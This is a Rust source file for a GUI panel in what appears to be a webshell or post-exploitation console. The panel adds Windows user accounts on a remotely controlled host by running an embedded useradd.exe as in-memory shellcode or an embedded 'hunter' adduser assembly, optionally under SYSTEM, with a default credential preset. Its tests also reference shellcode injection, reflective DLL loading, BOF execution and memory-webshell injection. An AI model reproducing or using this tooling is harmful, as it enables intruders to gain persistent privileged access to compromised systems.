//! Useradd panel (cpui port).

use super::*;

struct UseraddState {
    user: String,
    spawn_to: String,
    read_wait_ms: u32,
    output: String,
    console: String,
    show_raw: bool,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
    pending_label: String,
}

impl Default for UseraddState {
    fn default() -> Self {
        Self {
            user: "qaxnb123 qaxnb123".to_string(),
            spawn_to: DEFAULT_SHELLCODE_SPAWN_FILE.to_string(),
            read_wait_ms: 15000,
            output: String::new(),
            console: String::new(),
            show_raw: false,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
            pending_label: String::new(),
        }
    }
}

pub fn render_useradd(ui: &mut Ui<'_>, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::Useradd);

    let mut do_add1 = false;
    let mut do_add2 = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<UseraddState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            let label = st.pending_label.clone();
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                    st.console = format_spawn_tool_console(&label, &v);
                    st.show_raw = false;
                }
                Err(e) => {
                    let msg = format!("useradd 执行失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }
    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }
    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<UseraddState>(shell_id);
        let loading = st.pending.is_some();
        ui.row()
            .fill()
            .items_center()
            .px(10)
            .gap(6)
            .children(|ui| {
                ui.text("useradd · 添加用户")
                    .mono()
                    .text_sm()
                    .text_color(palette.text_primary);
                components::status_badge(ui, "Add1 / Add2", BadgeTone::Accent);
                ui.spacer();
                if loading {
                    if ui.button("取消").outline().small().clicked() {
                        do_cancel = true;
                    }
                    ui.spinner().size(12);
                }
            });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<UseraddState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前 useradd 请求");
    }

    {
        let st = state
            .workbench_store
            .get_or_default::<UseraddState>(shell_id);
        plugin_form_strip(ui, &palette, |ui| {
            let loading = st.pending.is_some();
            let can_run = !st.user.trim().is_empty();
            ui.row().w_fill().items_center().gap(6).children(|ui| {
                form_label(ui, &palette, "用户/密码:");
                form_input(ui, &mut st.user, 280.0, "用户名 密码，如 qaxnb123 qaxnb123");
                if ui
                    .button("Add1 · useradd.exe")
                    .ghost()
                    .small()
                    .disabled(loading || !can_run)
                    .tooltip("通过内置 useradd.exe (x64 原生 PE 内存加载) 添加用户")
                    .clicked()
                {
                    do_add1 = true;
                }
                if ui
                    .button("Add2 · hunter adduser")
                    .ghost()
                    .small()
                    .disabled(loading || !can_run)
                    .tooltip("通过内置 hunter.exe 的 adduser 命令添加用户")
                    .clicked()
                {
                    do_add2 = true;
                }
            });
            ui.row().w_fill().items_center().gap(6).children(|ui| {
                form_label(ui, &palette, "宿主进程:");
                form_input(ui, &mut st.spawn_to, 300.0, DEFAULT_SHELLCODE_SPAWN_FILE);
                form_label(ui, &palette, "等待(ms):");
                ui.number_input(&mut st.read_wait_ms, 1000..=MAX_SHELLCODE_WAIT_MS)
                    .w(90.0)
                    .small();
            });
            ui.text(
                "说明: 用户添加两个内置方法——Add1 通过内置 useradd.exe (x64 原生 PE 转内存加载) 添加用户；Add2 通过内置 hunter.exe 的 adduser 命令添加用户。参数格式“用户名 密码”（空格分隔）；需要 Windows x64 目标，若“全局 SYSTEM 上下文”已启用则宿主进程以 SYSTEM 启动。",
            )
            .text_sm()
            .text_color(palette.text_muted);
        });
    }

    let console_h = (ui.window_size().1 - 240.0).clamp(180.0, 520.0);
    ui.column().fill().px(10).py(8).children(|ui| {
        let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
            let st = state
                .workbench_store
                .get_or_default::<UseraddState>(shell_id);
            (
                st.pending.is_some(),
                st.last_task_id.clone(),
                st.last_elapsed_ms,
                st.last_meta.clone(),
                std::mem::take(&mut st.console),
                std::mem::take(&mut st.output),
                st.show_raw,
                st.error.take(),
            )
        };
        render_console_pane(
            ui,
            &palette,
            state,
            &format!("useradd_out_{shell_id}"),
            loading,
            tid.as_deref(),
            elapsed,
            meta.as_deref(),
            console_h,
            &mut console,
            &mut raw,
            &mut show_raw,
            &mut err,
        );
        let st = state
            .workbench_store
            .get_or_default::<UseraddState>(shell_id);
        st.console = console;
        st.output = raw;
        st.show_raw = show_raw;
        st.error = err;
    });

    if do_add1 || do_add2 {
        let st = state
            .workbench_store
            .get_or_default::<UseraddState>(shell_id);
        if st.pending.is_none() {
            let user_args = st.user.trim().to_string();
            if user_args.is_empty() {
                st.error = Some("请填写用户名和密码（格式：用户名 密码）".to_string());
            } else {
                let host = st.spawn_to.trim().to_string();
                let host = if host.is_empty() {
                    DEFAULT_SHELLCODE_SPAWN_FILE.to_string()
                } else {
                    host
                };
                let (label, args) = if do_add1 {
                    (
                        "useradd Add1 · useradd.exe",
                        spawn_pe_args(
                            USERADD_BYTES,
                            &format!("{host} {user_args}"),
                            st.read_wait_ms,
                            true,
                        ),
                    )
                } else {
                    (
                        "useradd Add2 · hunter adduser",
                        spawn_assembly_args(
                            HUNTER_BYTES,
                            &format!("adduser {user_args}"),
                            &host,
                            st.read_wait_ms,
                            true,
                        ),
                    )
                };
                st.error = None;
                st.pending_label = label.to_string();
                st.last_meta = Some(label.to_string());
                st.started_at = Some(Instant::now());
                st.pending = Some(backend.invoke_module(
                    shell_id,
                    "shellcode",
                    build_module_params("run", args),
                ));
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn format_json_value_formats_object_and_array_and_rejects_invalid() {
        let mut obj = r#"{"ok":true,"mode":"spawn"}"#.to_string();
        let mut err = Some("old".to_string());
        assert!(format_json_value_in_place(&mut obj, &mut err));
        assert!(err.is_none());
        assert!(obj.contains('\n'));
        assert!(obj.contains("\"mode\": \"spawn\""));

        let mut arr = r#"[1,2,3]"#.to_string();
        assert!(format_json_value_in_place(&mut arr, &mut err));
        assert!(err.is_none());
        assert!(arr.contains("  1,"));

        let mut bad = "{oops".to_string();
        assert!(!format_json_value_in_place(&mut bad, &mut err));
        assert_eq!(bad, "{oops");
        assert!(err.as_deref().unwrap_or("").contains("JSON 解析失败"));

        let mut empty = "   ".to_string();
        assert!(!format_json_value_in_place(&mut empty, &mut err));
        assert!(err.as_deref().unwrap_or("").contains("结果为空"));
    }

    #[test]
    fn console_formatters_work() {
        let ok = json!({
            "success": true,
            "module": "shellcode",
            "mode": "spawn",
            "shellcodeSize": 1234,
            "convertedFrom": "pe",
            "convertLog": "[+] mapped\n[+] reloc ok",
            "excuteFile": "C:\\Windows\\System32\\rundll32.exe",
            "readWaitTime": 3000,
            "terminate": true,
            "output": "hello from shellcode\nsecond line"
        });
        let text = format_console_result("shellcode", &ok);
        assert!(text.starts_with("[+] shellcode · spawn 执行成功\n"));
        assert!(text.contains("    shellcodeSize: 1234\n"));
        assert!(text.contains("[output]\nhello from shellcode\nsecond line\n"));

        let fail = json!({
            "success": false,
            "module": "shellcode",
            "mode": "pid",
            "error": {"code": "SHELLCODE_ERROR", "message": "inject failed"}
        });
        let text = format_console_result("shellcode", &fail);
        assert!(text.starts_with("[!] shellcode · pid 执行失败\n"));
        assert!(text.contains("[error]\nSHELLCODE_ERROR: inject failed\n"));

        let bof = json!({"success": true, "functionName": "go", "exitCode": 0, "output": "BOF ran: hello\n"});
        let text = format_console_result("bof", &bof);
        assert!(text.starts_with("[+] bof · go 执行成功\n"));
        assert!(text.contains("[output]\nBOF ran: hello\n"));

        let rdll = json!({
            "success": true,
            "dllSize": 9000,
            "exportName": "ReflectiveLoader",
            "returnText": "loaded ok"
        });
        let text = format_console_result("reflective_dll", &rdll);
        assert!(text.starts_with("[+] reflective_dll · ReflectiveLoader 执行成功\n"));
        assert!(text.contains("[output]\nloaded ok\n"));

        let list = json!({
            "success": true,
            "filterName": "wsnext_ms",
            "contexts": [{"path": "/app", "injected": true}]
        });
        let text = format_console_result("memshell", &list);
        assert!(text.starts_with("[+] memshell · list 完成\n"));
        assert!(text.contains("[contexts] (1)\n  /app  [已注入]\n"));

        let generic = json!({"success": true, "module": "info", "props": {"a": "b"}});
        let text = format_console_result("unknown", &generic);
        assert!(text.starts_with("[+] 执行成功\n"));
        assert!(text.contains("[raw]"));
    }
}
